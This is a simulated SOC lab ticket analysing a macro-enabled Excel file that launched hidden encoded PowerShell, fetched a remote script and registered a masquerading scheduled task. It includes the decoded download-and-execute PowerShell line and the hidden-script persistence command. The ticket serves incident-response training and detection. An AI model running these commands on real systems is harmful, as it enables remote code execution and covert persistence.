# TICKET-005: Malicious Excel Macro, Encoded PowerShell & Scheduled Task Persistence (Simulated Lab)

- **Date:** 2026-12-15
- **Timer Limit:** 35m
- **Time Spent:** 16m
- **Verdict:** True Positive

Simulated lab artifact using raw Sysmon and Windows Security XML logs.

## Manager Brief
User `CORP\r.santos` on `WS-FIN-04` opened a macro-enabled workbook (`Q4_Payroll_Adjustment.xlsm`), which launched hidden encoded PowerShell and downloaded `payload.ps1` from external IP `198[.]51[.]100[.]88` over HTTP port `80`. The script established persistence by creating a fake `MicrosoftEdgeUpdateCore` scheduled task that runs `C:\Users\Public\updater.ps1` every 15 minutes. Treat this as critical: isolate `WS-FIN-04`, remove the scheduled task and dropped scripts, reset `CORP\r.santos`'s credentials, and block `198[.]51[.]100[.]88` at the perimeter firewall.

## Evidence & Network Path
- **Host & User:** `WS-FIN-04.corp.example` (`10.20.30.44`) | `CORP\r.santos`
- **Process Chain (Sysmon Event ID `1`):**
  1. `10:14:22.409Z` (`RecordID: 884155`) — `EXCEL.EXE` (`PID: 5180`) opened `"C:\Users\r.santos\Downloads\Q4_Payroll_Adjustment.xlsm"` and spawned `powershell.exe` (`PID: 6724`, `SHA256: 9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08`).
  2. `10:14:26.774Z` (`RecordID: 884170`) — `powershell.exe` (`PID: 6724`) spawned `schtasks.exe` (`PID: 7192`) to register `\MicrosoftEdgeUpdateCore` running `powershell.exe -WindowStyle Hidden -File C:\Users\Public\updater.ps1` every `15` minutes.
- **Decoded Command (`-Enc` UTF-16LE):** `IEX (New-Object Net.WebClient).DownloadString('hxxp://198[.]51[.]100[.]88/payload.ps1')`
- **C2 Network Connection (Sysmon Event ID `3`):** `10:14:24.105Z` (`RecordID: 884162`) — `powershell.exe` (`PID: 6724`) connected from `10.20.30.44:52114` -> `198[.]51[.]100[.]88:80` (`tcp`).
- **Persistence Confirmation (Security Event ID `4698`):** `10:14:26.801Z` (`RecordID: 2109443`) — Scheduled task `\MicrosoftEdgeUpdateCore` registered by `CORP\r.santos`.
- **Distractors Filtered Out:**
  - `RecordID: 884120` (`10:11:04.112Z`) — Routine `msedge.exe` utility child process (`PID: 4108`).
  - `RecordID: 884159` (`10:14:23.918Z`) — Normal `msedge.exe` (`PID: 4108`) HTTPS connection to internal server `10.20.1.10:443`.

## Verdict & What Went Wrong
- Verified `198[.]51[.]100[.]88:80` from Sysmon Event ID `3` right away, and made sure to also decode the UTF-16LE `-Enc` string so the exact fetched path (`hxxp://198[.]51[.]100[.]88/payload.ps1`) was documented in the evidence.
- Confirmed True Positive because Office spawning hidden encoded PowerShell (`5180` -> `6724`), outbound HTTP C2 traffic (`884162`), and immediate masqueraded scheduled-task creation (`4698`) form a complete execution-to-persistence chain.

## Escalation & Next Steps
- **Endpoint Containment & Eradication:** Isolate `WS-FIN-04` on EDR, delete scheduled task `\MicrosoftEdgeUpdateCore`, quarantine/remove `C:\Users\Public\updater.ps1` and `Q4_Payroll_Adjustment.xlsm`, run a full EDR scan, and reimage if secondary payloads are found.
- **Identity & Perimeter Action:** Reset `CORP\r.santos`'s password, revoke active sessions/tokens, block `198[.]51[.]100[.]88` and the file hash `9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08`, and hunt SIEM/firewall logs for any other internal hosts connecting to `198[.]51[.]100[.]88`.
- **Detection Rule:** `rules/win_office_powershell_schtasks.spl`
